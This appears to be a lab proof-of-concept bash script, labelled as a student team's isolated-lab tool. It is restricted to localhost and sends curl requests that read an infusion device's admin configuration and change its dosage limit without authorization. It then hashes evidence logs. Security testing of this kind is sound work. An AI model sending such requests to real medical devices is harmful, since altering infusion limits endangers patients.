#!/usr/bin/env bash
set -euo pipefail

TARGET_HOST="127.0.0.1"
TARGET_URL="http://${TARGET_HOST}:8080"
SCRIPT_DIR="$(cd "$(dirname "$0")" && pwd)"
LOG_DIR="$SCRIPT_DIR/logs"
mkdir -p "$LOG_DIR"

echo "============================================================"
echo "  第 17 組 - 受控隔離實驗室 PoC 漏洞驗證與日誌證據收集工具"
echo "============================================================"

# 對應 SRS FA-1：授權白名單檢查（僅允許本機隔離回環位址）
if [[ "$TARGET_HOST" != "127.0.0.1" ]]; then
  echo "❌ [安全閘門攔截] 目標位址 $TARGET_HOST 不在授權白名單（127.0.0.1）內，終止執行！"
  exit 1
fi
echo "✅ [安全閘門通過] target_allowlist 驗證成功（僅針對本機隔離靶機 $TARGET_URL）"
echo ""

echo "--- [測試 1/3] 正常臨床狀態監控（驗證臨床零干擾）---"
HTTP_CODE_1=$(curl -s -o /tmp/poc_res1.json -w "%{http_code}" "${TARGET_URL}/status")
echo "GET ${TARGET_URL}/status -> HTTP ${HTTP_CODE_1}"
cat /tmp/poc_res1.json
echo -e "\n"

echo "--- [測試 2/3] 未授權讀取醫療設備敏感組態（PoC 驗證）---"
HTTP_CODE_2=$(curl -s -o /tmp/poc_res2.json -w "%{http_code}" "${TARGET_URL}/api/admin/config")
echo "GET ${TARGET_URL}/api/admin/config -> HTTP ${HTTP_CODE_2}"
cat /tmp/poc_res2.json
echo -e "\n"

echo "--- [測試 3/3] 未授權修改輸液給藥上限參數（高危臨床風險 PoC）---"
HTTP_CODE_3=$(curl -s -o /tmp/poc_res3.json -w "%{http_code}" \
  -X POST "${TARGET_URL}/api/admin/config" \
  -H "Content-Type: application/json" \
  -d '{"dosage_limit_ml_per_hr": 250}')
echo "POST ${TARGET_URL}/api/admin/config -> HTTP ${HTTP_CODE_3}"
cat /tmp/poc_res3.json
echo -e "\n"

echo "============================================================"
echo "  📦 Log Collector：自動產出多機證據日誌 SHA-256 雜湊值"
echo "============================================================"
sha256sum "$LOG_DIR"/*.log 2>/dev/null | tee "$LOG_DIR/evidence_sha256.txt" || echo "（尚無日誌檔）"
echo ""
echo "✅ 證據雜湊已留存於：$LOG_DIR/evidence_sha256.txt"
